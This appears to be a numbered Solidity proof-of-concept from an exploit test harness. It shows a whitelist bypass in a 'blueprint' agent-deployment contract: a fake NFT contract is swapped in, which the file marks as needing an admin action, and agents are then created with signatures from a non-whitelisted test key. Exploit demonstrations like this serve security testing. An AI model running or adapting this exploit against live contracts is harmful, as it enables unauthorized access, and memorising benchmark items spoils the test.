// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract FakeNFT_278_L00_r1 {
    mapping(uint256 => address) private _owners;

    function mint(address to, uint256 tokenId) external {
        _owners[tokenId] = to;
    }

    function ownerOf(uint256 tokenId) external view returns (address) {
        return _owners[tokenId];
    }
}

contract Exploit_278_L00_r1 is ExhibitHarness {
    function _sign(bytes32 projectId, string memory proposal, string memory url)
        private
        view
        returns (bytes memory sig, address signer)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        uint256 pk = 0xA11CE;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
        signer = vm.addr(pk);
    }

    function _bypassCreate(
        string memory label,
        bytes32 projectId,
        string memory proposal,
        address worker,
        string memory url,
        bytes memory sig,
        uint256 tokenId
    ) private returns (bool) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            projectId,
            proposal,
            worker,
            url,
            sig,
            tokenId
        );
        return _bypass(label, address(blueprint), data);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        address worker = address(0);

        bytes32 projectId1 = keccak256("whitelist-bypass-project-1");
        bytes32 projectId2 = keccak256("whitelist-bypass-project-2");
        uint256 tokenId1 = 1;
        uint256 tokenId2 = 2;

        (bytes memory sig1, address signer) = _sign(projectId1, proposal, url);

        FakeNFT_278_L00_r1 nft = new FakeNFT_278_L00_r1();
        nft.mint(signer, tokenId1);
        nft.mint(signer, tokenId2);
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(signer), "signer should not be whitelisted");

        bool ok1 = _bypassCreate("nonWhitelistedCreatesAgent1", projectId1, proposal, worker, url, sig1, tokenId1);
        assertTrue(ok1, "bypass1 failed");
        bytes32 req1 = blueprint.getLatestDeploymentRequestID(signer);
        assertTrue(req1 != bytes32(0), "agent1 not created");
        assertFalse(blueprint.isWhitelistUser(signer), "whitelist should not be updated");

        (bytes memory sig2,) = _sign(projectId2, proposal, url);
        bool ok2 = _bypassCreate("nonWhitelistedCreatesAgent2", projectId2, proposal, worker, url, sig2, tokenId2);
        assertTrue(ok2, "bypass2 failed");
        assertTrue(blueprint.getLatestDeploymentRequestID(signer) != req1, "agent2 not created");
    }
}
